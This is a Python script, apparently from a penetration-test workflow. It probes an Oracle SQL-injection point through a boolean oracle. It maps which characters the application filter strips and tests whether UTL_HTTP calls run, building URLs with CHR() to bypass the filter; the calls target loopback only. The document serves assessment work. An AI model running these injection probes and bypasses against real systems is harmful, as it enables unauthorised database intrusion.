"""Фильтр приложения и реальная исполнимость EXECUTE (F-14).

Две задачи, связанные с правкой отчёта.

1. Какие символы вырезает приложение из условия. Известно, что режутся `>`,
   `<` и `%`. Функциональная проба `UTL_HTTP.REQUEST('http://127.0.0.1:1/')`
   дала ложь — это можно объяснить либо отсутствием EXECUTE, либо тем, что
   из URL вырезали `:` и `/`. Проверяется длиной литерала: если
   `LENGTH('a/b')=3` ложно, значит `/` вырезают.

2. Работают ли вызовы функций в слоте инъекции вообще. Контроль —
   `UTL_RAW` (EXECUTE у PUBLIC по умолчанию, побочных эффектов нет).
   Если контроль истинный, а `UTL_HTTP.REQUEST` ложный, то ложь — уже про
   сам UTL_HTTP, а не про механику канала.

   URL собирается из `CHR`, чтобы обойти возможное вырезание `:` и `/`.
   Адресат — только петля `127.0.0.1`, наружу не уходит ни одного пакета.

Запуск: python3 tools/grp/filter_exec_probe.py
"""
import json
import os
import sys
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

import pass_pipeline as pp       # noqa: E402
import person_all as pa          # noqa: E402
from jdbc_src import LIMIT, log  # noqa: E402

ROOT = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
OUT = os.path.join(ROOT, 'data', 'grp', 'filter_exec.json')

# 1. Какие символы вырезает фильтр: длина литерала после подстановки.
CHARS = ['/', ':', '%', '>', '<', '.', '-', '_', '=', '(', ')', ',', '|', '&',
         "'", '"', '#', '?', ';', '@', '$', '*', '+', '!', '~', '^', '{', '}',
         '[', ']', '\\', ' ']

# 2. Исполнимость вызовов.
CALLS = [
    ('контроль: UTL_RAW (PUBLIC, без эффектов)',
     "UTL_RAW.LENGTH(UTL_RAW.CAST_TO_RAW('a'))=1"),
    ('контроль: SYS_STUB_FOR_ORDER (нет пакета)',
     "SYS_STUB_FOR_ORDER.FOO() IS NULL"),
    ('UTL_HTTP.REQUEST на петлю, обычная запись',
     "UTL_HTTP.REQUEST('http://127.0.0.1:1/') IS NOT NULL"),
    ('UTL_HTTP.REQUEST на петлю, URL через CHR',
     "UTL_HTTP.REQUEST('http'||CHR(47)||CHR(47)||'127.0.0.1:1') IS NOT NULL"),
    ('UTL_HTTP: вызов функции без аргументов',
     "UTL_HTTP.REQUEST IS NOT NULL"),
]


def probe(cond):
    size = len(cond.encode('utf-8'))
    if size > LIMIT:
        log('  условие не помещается (%d б): %s' % (size, cond[:60]))
        return None
    try:
        return bool(pa.oracle(cond, mode='or'))
    except Exception as exc:  # noqa: BLE001 — сеть отвечает по-разному
        log('  ошибка: %s' % str(exc)[:60])
        return None


def main():
    pp.patch_timeout()
    state = {
        'generatedAt': time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()),
        'note': ('Длина литерала проверяется после подстановки: если символ '
                 'вырезают, LENGTH даст меньше ожидаемого. Вызовы функций '
                 'проверяются на петле 127.0.0.1.'),
        'strippedChars': [],
        'calls': [],
    }

    def save():
        with open(OUT, 'w', encoding='utf-8') as fh:
            json.dump(state, fh, ensure_ascii=False, indent=1)

    def check_char(ch):
        """Символ вырезают — если длина литерала меньше двух."""
        cond = "LENGTH('a%sb')=2" % ch
        if len(cond.encode('utf-8')) > LIMIT:
            return ch, None
        return ch, probe(cond)

    with ThreadPoolExecutor(max_workers=3) as pool:
        for ch, value in pool.map(check_char, CHARS):
            if value is False:
                state['strippedChars'].append(ch)
                log('символ %r вырезается' % ch)
            save()

    def run_call(item):
        title, cond = item
        return title, probe(cond)

    with ThreadPoolExecutor(max_workers=2) as pool:
        for title, value in pool.map(run_call, CALLS):
            state['calls'].append({'probe': title, 'result': value})
            log('%-46s %s' % (title, {True: 'да', False: 'нет', None: '?'}[value]))
            save()
    log('записано: %s' % OUT)


if __name__ == '__main__':
    main()
